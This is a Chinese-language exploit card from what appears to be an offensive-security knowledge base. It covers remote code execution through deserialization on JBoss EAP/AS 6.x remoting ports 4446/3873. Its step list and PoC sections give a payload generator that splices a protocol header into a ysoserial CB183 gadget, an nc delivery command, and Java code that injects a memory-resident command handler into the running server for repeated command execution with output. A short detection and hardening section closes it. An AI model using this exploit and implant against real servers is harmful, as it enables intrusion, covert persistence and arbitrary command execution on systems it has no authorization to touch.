---
id: web-java-component-jboss-remoting-serverinvocationhandler-rpc-echo
title: JBoss EAP/AS 6.x remoting（4446/3873）反序列化 RCE 与 ServerInvocationHandler 注入 RPC 回显
type: scenario
domain: web
path: web/java/component
technique: jboss-remoting-deserialization-serverinvocationhandler-rpc-echo
aliases:
- JBoss EAP/AS 6.* RCE
- JBoss 4446 反序列化
- 3873 反序列化
- remoting3 协议版本 22
- 77 01 16 79
- ServerInvocationHandler 注入
- addInvocationHandler
- JBoss RPC 回显
tags:
- web
- java
- jboss
- remoting
- deserialization
- rce
- echo
- serverinvocationhandler
- classloader
- jndi
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: JBoss EAP/AS <= 6.*（原文标题标记）
verification:
  verified_by: verifier-V825
  verified_at: '2026-11-15T17:53:28+08:00'
  notes: '已对照原文 content.md 与全部16图核对：img01 推文与标题为 JBoss EAP/AS <= 6.* RCE（JoaomatosF/Alligator 2019）；img05 netstat 显示 3873/4446 监听；img06 抓包帧 AC ED 00 05 77 01 16 79 与 TC_BLOCKDATA(0x77)/长度0x01/协议版本0x16=22/TC_RESET(0x79) 标注及 ServerThread ''Supported versions: 1,2,22''；img07 CB183 链弹计算器；img08-12 processInvocation→versionedRead→read→getSerializationType=java→receiveObjectVersion2_2→readObject；img13 ((SocketServerInvoker)((ServerThread)this).invoker).handlers 中 ASD=JbossInvocationHandler；img14 客户端 setSubsystem(Y4er)+invoke(dir) 回显 jboss-6.1.0.Final/bin 目录；img15 服务端日志『接收到命令：whoami/dir』（JBossAS 6.1.0.Final）；img16 ProducerManagerImpl#readExternal 的 InitialContext/lookup JNDI gadget。卡片帧替换（aced 前4字节+77011679+余下序列化数据）、CB183、addInvocationHandler 反射注册与 RPC 回显、3873 端口均与原文/图一致。affected_versions 按原文标题 <=6.* 标记（演示 6.1.0.Final），非猜测。dedup 与 4.2.3 卡为不同版本/端口/回显方式（原卡写文件），成立；dup-scan 无涉及 pair。未验证点：未本机复现。'
---

## 一句话结论

JBoss EAP/AS <= 6.* 的 remoting 端口 4446（原文实测 3873 也可利用）在完成版本协商后会把后续数据交给 Java 原生反序列化（`ServerThread.versionedRead → SerializableUnMarshaller.read → JavaSerializationManager.receiveObject → ObjectInputStream.readObject`），用 ysoserial CB183 链即可 RCE；更进一步，反序列化载荷可在当前 `ServerThread` 中反射拿到 `SocketServerInvoker` 并调用 `addInvocationHandler` 注册一个自定义 `ServerInvocationHandler`，之后用 JBoss remoting 客户端指定 subsystem 调用即可反复执行命令并直接拿到输出——把一次盲打的反序列化变成常驻内存的 RPC 命令回显通道。

## 原理

- **端口与协议**：JBoss 默认监听 1098/4444/4445/4446/4447/4457/8083 等，其中 4446 为 remoting3 的 remote server connector（原文 netstat 还看到 3873）。客户端先发 `AC ED 00 05`，服务端回 `AC ED 00 05`；随后客户端发送 `77 01 16 79` + 序列化体。`0x77` 为 `TC_BLOCKDATA`（长度 `0x01`），其数据 `0x16` 是**协议版本 22**，`0x79` 为 `TC_RESET`；服务端日志在版本不支持时会提示 `Supported versions: 1,2,22`。
- **进入原生反序列化**：`ServerThread.processInvocation` 读取版本，`versionedRead` 的 `switch(version)` 在 1/2/22 分支调用 `unmarshaller.read(inputStream, null, version)`；`SerializableUnMarshaller.read` 通过 `SerializationStreamFactory.getManagerInstance(getSerializationType())` 取到 `java` 序列化管理器，`JavaSerializationManager.receiveObject/receiveObjectVersion2_2` 最终执行 `ObjectInputStream.readObject()` 触发 gadget。
- **gadget**：原文用 ysoserial 的 `CommonsBeanutils183NOCC`（CB183）生成载荷；JBoss 自带 commons-beanutils/commons-collections（堆栈可见 `BeanComparator`），无需额外依赖。
- **载荷投递**：保留序列化流前 4 字节 `AC ED 00 05`，插入 `77 01 16 79`，其余字节原样拼接，`cat payload.ser | nc <host> 4446` 发送；Wireshark 可见 `AC ED 00 05 77 01 16 79` 后紧跟 `73 72 ...`（TC_OBJECT/TC_CLASSDESC）。
- **RPC 回显（本文重点）**：反序列化模板类（Loader）的 static 块把 `JbossInvocationHandler` 的字节码 base64 解码，用 `URLClassLoader.defineClass` 动态定义并实例化；当前线程就是 `ServerThread`，反射其私有字段 `invoker` 得到 `SocketServerInvoker`，调用 `addInvocationHandler("Y4er", handler)` 把 handler 放进运行中的 handler 表（调试可见 handler map 中新增 `ASD`/`Y4er`）。handler 实现 `ServerInvocationHandler#invoke(InvocationRequest)`：取 `invocationRequest.getParameter()` 作为命令，Windows 用 `cmd /c`、其他系统用 `bash -c`，用 Scanner 读进程输出并返回。
- **为什么能回显**：handler 注册在存活的 `SocketServerInvoker` 上，后续正常的 remoting 请求会按 subsystem 名路由到该 handler；攻击者用 JBoss remoting 客户端 `setSubsystem("Y4er")` 后 `invoke("dir")`，命令输出作为 RPC 返回值直接打印，无需文件写入或出网通道，且 handler 常驻内存、可反复调用。
- **附加 JNDI gadget**：`org.jboss.ejb3.mdb.ProducerManagerImpl#readExternal` 从可控属性构造 `InitialContext` 并对可控 `factoryLookup` 调用 `lookup`，形成 JNDI 注入 gadget（原文仅给出代码截图，未展开利用）。

## 触发条件

- 目标为 JBoss EAP/AS <= 6.*（原文演示 JBoss 6.1.0.Final），4446 或 3873 端口可达且未做反序列化白名单。
- classpath 存在可用 gadget（如 commons-beanutils + commons-collections，支持 CB183）。
- 能向端口发送原始二进制数据（nc/脚本）；RPC 回显还需能使用 jboss-remoting 2.5.4.SP5 客户端库，且动态 defineClass/反射在目标 JDK 上可用（JDK 8 等）。
- 目标进程未启用 JEP 290 反序列化过滤器或自定义 `ObjectInputFilter`。

## 利用步骤

1. 扫描目标端口（4446/3873），确认 JBoss 版本与 remoting 服务；向 4446 发送 `AC ED 00 05`，收到同样 4 字节响应即确认入口。
2. 用 ysoserial 生成 CB183 载荷；准备 `JbossInvocationHandler` 字节码（base64 内嵌）与 Loader 模板类。
3. 构造 `payload.ser`：`AC ED 00 05` + `77 01 16 79` + 原序列化体，发送：
   ```bash
   cat payload.ser | nc <host> 4446 | hexdump -C
   ```
4. 载荷执行后 handler 已注册到存活 invoker；用 JBoss remoting 客户端连接同一端口，指定 subsystem 调用命令：
   ```java
   InvokerLocator locator = new InvokerLocator("socket://<host>:4446/");
   Client client = new Client(locator);
   client.setSubsystem("Y4er");
   client.connect();
   System.out.println(client.invoke("dir"));   // 直接得到命令输出
   client.disconnect();
   ```
5. 反复调用 `invoke("whoami")`、`invoke("dir")` 等验证稳定回显；服务端日志出现 `接收到命令: ...`。

## PoC

载荷构造函数（原文核心逻辑，省略完整 base64 字节码）：

```java
// JbossInvocationHandler implements ServerInvocationHandler, Runnable
public Object invoke(InvocationRequest req) throws Throwable {
    String cmd = (String) req.getParameter();
    String[] cmds = System.getProperty("os.name").toLowerCase().contains("win")
        ? new String[]{"cmd", "/c", cmd} : new String[]{"bash", "-c", cmd};
    Scanner s = new Scanner(Runtime.getRuntime().exec(cmds).getInputStream(), "gbk").useDelimiter("\\A");
    return s.hasNext() ? s.next() : "no result";
}
// Loader static 块：defineClass(handler 字节码) → newInstance()
// 反射 current ServerThread.invoker → SocketServerInvoker.addInvocationHandler("Y4er", handler)
```

```java
// 生成端：CB183 载荷 + 协议头替换
Object calc = new CommonsBeanutils183NOCC().getObject("CLASS:Loader");
byte[] ser = Serializer.serialize(calc);
byte[] out = ArrayUtils.addAll(
    ArrayUtils.addAll(Arrays.copyOfRange(ser, 0, 4), new byte[]{0x77,0x01,0x16,0x79}),
    Arrays.copyOfRange(ser, 4, ser.length));
Files.write(out, new File("payload.ser"));
```

原文实测：发送后 Wireshark 中命中 `AC ED 00 05 77 01 16 79 73 72 ...` 并弹出计算器；随后客户端 `setSubsystem("Y4er").invoke("dir")` 返回 `E:\jboss-6.1.0.Final\bin` 目录列表，服务端日志打印“接收到命令: whoami / dir”。

## 变体与关联

- **端口/版本扩展**：4446 与 3873 均可利用；remoting 支持 rmi/socket/http 多种 transport，其它 transport 也可能暴露同类反序列化入口，可逐个探测。
- **与 JBoss 4.2.3 4446 卡的关系**：[[web-java-component-jboss-4-2-3-4446-deserialization]] 已记录同端口的 `AC ED 00 05 + 77 01 16 79` 投递格式但未解释帧结构；本卡补充协议版本 22 的成因（`0x16` 即 version 22，`Supported versions: 1,2,22`），并新增 6.x 版本与 RPC 回显能力。
- **回显替代方案**：若不注册 handler，可用写文件/出网/DNS 等方式回显；JNDI gadget（`ProducerManagerImpl#readExternal`）可作为另一条利用路径。
- **其它 JBoss 反序列化入口**：[[web-java-component-jboss-cve-2017-12149-invoker-readonly-deserialization]]（/invoker/readonly）与 [[web-java-component-jboss-jexboss-jmxinvokerservlet-deserialization]]（JMXInvokerServlet）可配合本卡的 RPC 回显思路（若目标同样存在 remoting 服务）。

## 检测与防御

- 关闭或限制 4446/3873 等 remoting 端口的外部可达性，按需移除 remoting 服务；升级 JBoss EAP/AS 至受支持版本。
- 对反序列化入口启用 JEP 290 `ObjectInputFilter`/白名单，禁止 commons-collections、commons-beanutils 等危险 gadget 类；尽量不把 commons-beanutils 放入应用 classpath。
- 检测：TCP 4446/3873 收到以 `AC ED 00 05 77 01 16 79` 开头的原始流量；进程日志出现 `Cannot read data for Version`、`InvocationTargetException`/`BeanComparator` 反序列化异常；运行期出现 `defineClass`、`addInvocationHandler`、异常 subsystem 名等行为。
- 加固：最小化 JBoss 模块（不部署不需要的 remoting/EJB3 组件），对 remoting 客户端做认证与加密，监控 handler 表与 JVM 内动态类加载。
